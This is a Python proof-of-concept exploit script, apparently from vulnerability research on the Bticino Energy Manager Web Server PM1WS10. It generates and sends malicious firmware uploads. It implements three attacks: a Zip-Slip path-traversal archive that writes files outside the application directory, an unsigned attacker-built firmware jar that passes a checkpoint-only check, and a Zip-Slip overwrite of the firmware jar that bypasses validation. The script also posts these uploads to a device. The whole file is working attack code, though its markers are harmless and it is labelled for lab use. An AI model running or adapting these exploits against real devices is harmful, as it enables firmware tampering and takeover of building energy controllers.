#!/usr/bin/env python3
"""B15-04 - Bticino Energy Manager Web Server PM1WS10, FW 32.255.4.0.1 (wsmeasure.jar)

PoC generator / sender for the firmware-upload endpoint  POST /x/raw?upload
(handled by plugins.wsmeasure.user.httpRawEvent -> user.upload(".", body)).

  gen zipslip  : plugin *.zip whose entries carry "../" (CWE-23). user.unzip() only checks
                 entry.getName().startsWith(<zip base name>) and then writes
                 new File("plugins", entryName) with no canonicalisation -> files land
                 outside the application directory. No checkpoint check on this branch.
  gen jar      : attacker-built wsmeasure.jar. The only validation is
                 validateJarUpload(): the "checkpoint" value of the uploaded jar's own
                 wsmeasure.manifest must be >= the running CHECKPOINT (15). No signature.
  gen zipjar   : *.zip branch used to overwrite wsmeasure.jar itself with a jar whose
                 checkpoint is BELOW the running one -> bypasses validateJarUpload().

Each `gen` writes  <out>.body  (raw multipart body, what `send` posts) and
<out>.http  (complete request as consumed by poc/emu/UploadHarness.java).

Usage (against a lab device / emulation only):
  poc.py gen zipslip -o /tmp/req1 --vendor-jar wsmeasure.jar
  poc.py send https://192.168.1.10/ --cookie "key=<session key>" --body /tmp/req1.body
"""
import argparse
import hashlib
import http.client
import io
import os
import re
import ssl
import sys
import zipfile

BOUNDARY = "----B15WebKitFormBoundary7f3a9c51"


def multipart(filename, blob, field="file"):
    """Exactly what the Upgrade page's <form enctype=multipart/form-data> posts."""
    head = (
        f"--{BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode()
    return head + blob + f"\r\n--{BOUNDARY}--\r\n".encode()


def http_request(body, host, cookie):
    return (
        f"POST /x/raw?upload HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Cookie: {cookie}\r\n"
        f"Content-Type: multipart/form-data; boundary={BOUNDARY}\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode() + body


def sha256(data):
    return hashlib.sha256(data).hexdigest()


def craft_jar(vendor_jar, checkpoint, marker_text):
    """Copy of the vendor jar; only wsmeasure.manifest (attacker-controlled 'checkpoint')
    is rewritten and one marker entry is added. Nothing is signed."""
    out = io.BytesIO()
    with zipfile.ZipFile(vendor_jar) as zin, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zout:
        for info in zin.infolist():
            if info.is_dir():
                continue
            data = zin.read(info)
            if info.filename == "wsmeasure.manifest":
                text = data.decode()
                new, n = re.subn(r"(?m)^checkpoint=\d+$", f"checkpoint={checkpoint}", text)
                if n != 1:
                    sys.exit("unexpected wsmeasure.manifest: " + text)
                data = new.encode()
            _put(zout, info.filename, data)
        _put(zout, "B15-04-ATTACKER-CONTROLLED.txt", marker_text)
    return out.getvalue()


def _put(z, name, data):
    """Deterministic entry (fixed timestamp, no external attributes)."""
    info = zipfile.ZipInfo(name, date_time=(2026, 1, 1, 0, 0, 0))
    info.compress_type = zipfile.ZIP_DEFLATED
    info.external_attr = 0o600 << 16
    z.writestr(info, data)


def build_zip(entries):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in entries:
            _put(z, name, data)
    return out.getvalue()


def emit(out, filename, blob, host, cookie):
    body = multipart(filename, blob)
    with open(out + ".body", "wb") as f:
        f.write(body)
    with open(out + ".http", "wb") as f:
        f.write(http_request(body, host, cookie))
    print(f"[poc] upload filename : {filename}")
    with zipfile.ZipFile(io.BytesIO(blob)) as z:
        for info in z.infolist():
            if ".." in info.filename or "B15-04" in info.filename or info.filename == "wsmeasure.manifest":
                print(f"[poc]   entry         : {info.filename!r} ({info.file_size} bytes)")
        print(f"[poc]   ... {len(z.infolist())} entries total")
    print(f"[poc] blob sha256      : {sha256(blob)}")
    print(f"[poc] wrote {out}.body ({len(body)} bytes) and {out}.http")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    g = sub.add_parser("gen")
    g.add_argument("kind", choices=["zipslip", "jar", "zipjar"])
    g.add_argument("--vendor-jar", required=True)
    g.add_argument("-o", "--out", required=True)
    g.add_argument("--checkpoint", type=int, default=999999)
    g.add_argument("--slip-file", default="/tmp/B15-04_ZIPSLIP_PROOF.txt",
                   help="absolute path (inside the device) for the harmless Zip-Slip marker")
    g.add_argument("--host", default="192.168.1.10")
    g.add_argument("--cookie", default="key=0000000000000000000000000000000000000000")

    s = sub.add_parser("send", help="POST a generated *.body to a lab device")
    s.add_argument("url")
    s.add_argument("--cookie", required=True, help='session cookie, e.g. "key=..." (any PIN holder)')
    s.add_argument("--body", required=True)

    a = ap.parse_args()
    if a.cmd == "send":
        body = open(a.body, "rb").read()
        m = re.match(r"(https?)://([^/:]+)(?::(\d+))?(/.*)?", a.url)
        conn = (http.client.HTTPSConnection(m.group(2), int(m.group(3) or 443), context=ssl._create_unverified_context(), timeout=30)
                if m.group(1) == "https" else http.client.HTTPConnection(m.group(2), int(m.group(3) or 80), timeout=30))
        ctype = f"multipart/form-data; boundary={BOUNDARY}"
        conn.request("POST", "/x/raw?upload", body=body, headers={"Cookie": a.cookie, "Content-Type": ctype})
        resp = conn.getresponse()
        print(resp.status, resp.reason, repr(resp.read()))
        print("[poc] 'ok'    -> file accepted / written", "\n[poc] 'error' -> rejected by validateJarUpload()")
        return
    if a.kind == "zipslip":
        # plugins/evil/ + 8 x ".." -> filesystem root; extra ".." at "/" are harmless.
        rel = "evil/" + "../" * 8 + a.slip_file.lstrip("/")
        blob = build_zip([("evil/", b""),
                          (rel, b"B15-04 Zip-Slip proof: written by plugins.wsmeasure.user.unzip()\n")])
        emit(a.out, "evil.zip", blob, a.host, a.cookie)
    elif a.kind == "jar":
        blob = craft_jar(a.vendor_jar, a.checkpoint, "B15-04 proof: attacker-built firmware jar (checkpoint=%d)\n" % a.checkpoint)
        emit(a.out, "wsmeasure.jar", blob, a.host, a.cookie)
    else:
        jar = craft_jar(a.vendor_jar, a.checkpoint, "B15-04 proof: planted via Zip-Slip (checkpoint=%d < 15)\n" % a.checkpoint)
        # plugins/evil/../../wsmeasure.jar == ./wsmeasure.jar (the application firmware itself)
        blob = build_zip([("evil/", b""), ("evil/../../wsmeasure.jar", jar)])
        emit(a.out, "evil.zip", blob, a.host, a.cookie)


if __name__ == "__main__":
    main()
